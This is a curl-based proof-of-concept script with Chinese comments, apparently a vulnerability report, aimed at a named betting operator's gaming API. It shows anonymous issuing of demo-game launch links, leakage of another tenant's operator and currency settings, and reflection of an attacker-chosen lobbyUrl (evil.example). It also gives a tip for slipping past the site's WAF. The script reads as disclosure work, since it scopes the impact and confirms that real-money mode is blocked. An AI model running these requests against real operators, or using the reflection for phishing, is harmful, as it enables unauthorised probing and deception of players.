# gaming-api launch-url：mode=FUN 匿名签发 + 跨租户配置错配 + lobbyUrl 反射
# 前置：零 Cookie / 零 Authorization / 零设备头；需要目标站点前端实际使用的 country/group/platform/locale 组合
#       （从站点 JS chunk / HAR 里捞，错组合会落网关 catch-all 401）
# 本机有系统代理时 curl 加 --noproxy '*'，否则会落到代理页

UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
NA='https://gaming-api.<operator-domain>'        # 本靶 NA 站：gaming-api.premierbet.com，路径前缀 /na
AO='https://gaming-api.<operator-domain>.co.ao'  # 本靶 AO 站：gaming-api.premierbet.co.ao，无前缀

# ── 0) 公开游戏目录拿真实 game id（同样零凭据）
curl -sS --noproxy '*' -A "$UA" \
  "$NA/na/v1/casino/games/search?searchText=slot&country=NA&platform=desktop&locale=en&group=g4&limit=3"
# 期望：200 {"data":{"games":[{"id":"15787","displayName":"...","providerDisplayName":"VoltEnt",...}]}}

# ── 1) FUN 模式签发第三方游戏启动链接（核心判据）
curl -sS --noproxy '*' -A "$UA" \
  "$NA/na/v1/casino/game/15787/launch-url?country=NA&platform=desktop&locale=en&group=g4&mode=FUN&lobbyUrl=https://evil.example/zz"
# 期望：200，launchUrl 形如
#   https://gamelaunch.<provider>.com/<token>/gamelauncher
#     ?operator=<另一租户>&game=<providerGameId>&mode=demo&lang=en
#     &lobbyUrl=https%3a%2f%2fevil.example%2fzz&platform=mobile
# 三个观测点：
#   · operator 不是本站租户（本靶 NA 站下发 <other-tenant>）
#   · lobbyUrl 与传入值完全一致 → 任意反射
#   · platform 被服务端强制改成 mobile（入参 desktop 不生效，别用它判断请求是否被接受）

# ── 2) 签发的链接匿名可加载为可玩 demo 页（证明是平台真实签发物，不是拼出来的字符串）
curl -sS --noproxy '*' -o demo.html -w 'HTTP %{http_code} size=%{size_download}\n' '<launchUrl>'
# 期望：200 text/html，body 为 <!doctype html><html lang="en">... 的 provider 启动页

# ── 3) 真实模式门禁（危害边界，必须做）
curl -sS --noproxy '*' -A "$UA" -o - -w ' HTTP %{http_code}\n' \
  "$NA/na/v1/casino/game/15787/launch-url?country=NA&platform=desktop&locale=en&group=g4&mode=REAL"
# 期望：401 {"status":401,"error":"Unauthorized"}
# 补测：附加 sessionId / userId / playerId / externalUserID 伪装参数，以及 /v2 /v3 同名接口，应同样 401/403

# ── 4) 跨站点/跨租户错配（换站点看 currency 与 lobby 域是否仍是别的市场）
curl -sS --noproxy '*' -A "$UA" \
  "$AO/v1/casino/game/14583/launch-url?country=AO&platform=desktop&locale=en&group=g2&mode=FUN"
# 期望：200，launchUrl 内 currency=<非本站本位币>、lobbyUrl=https%3a%2f%2f<其它市场域名>%2f

# ── 5) 阴性对照（区分网关 catch-all 与业务层）
curl -sS --noproxy '*' -A "$UA" -o /dev/null -w 'bogus-path=%{http_code}\n' "$NA/na/v1/zzq-not-exist-9f3a"   # 401 网关 catch-all
curl -sS --noproxy '*' -A "$UA" -o /dev/null -w 'bad-game=%{http_code}\n' \
  "$NA/na/v1/casino/game/999999999/launch-url?country=NA&platform=desktop&locale=en&group=g4&mode=FUN"       # 404 GAME_NOT_FOUND
curl -sS --noproxy '*' -A "$UA" -o /dev/null -w 'free-spins=%{http_code}\n' "$NA/v1/free-spins?userId=1"      # 401
curl -sS --noproxy '*' -A "$UA" -o /dev/null -w 'favourite=%{http_code}\n' \
  -X POST "$NA/na/v1/casino/game/15787/favourite"                                                             # 403

# ── 判据小结
# 成立：mode=FUN 零凭据 200 且 body 返回平台签发的 provider 启动链接（含 operator/currency/lobbyUrl 参数）
# 失败常见原因
#   · 401 网关 catch-all → country/group/locale 组合与该站不匹配，换该站前端真实的组合
#   · 404 GAME_NOT_FOUND → 目录里拿的 id 已下架，或该 provider 在本站点未开通，换 games/search 里另一个 id
#   · 403 → 边缘 WAF，补浏览器 UA 与 Origin，降频

# ── 影响面
# 泄露：站点租户绑定关系（operator）、货币配置（currency）、其他市场的 lobby 域名 → 可做运营对账混淆与钓鱼式落地页
# 未泄露：真实玩家会话、真实启动令牌（mode=REAL 恒 401/403）
# 反射：lobbyUrl 未校验白名单，可把任意第三方地址塞进平台签发的启动链接尾部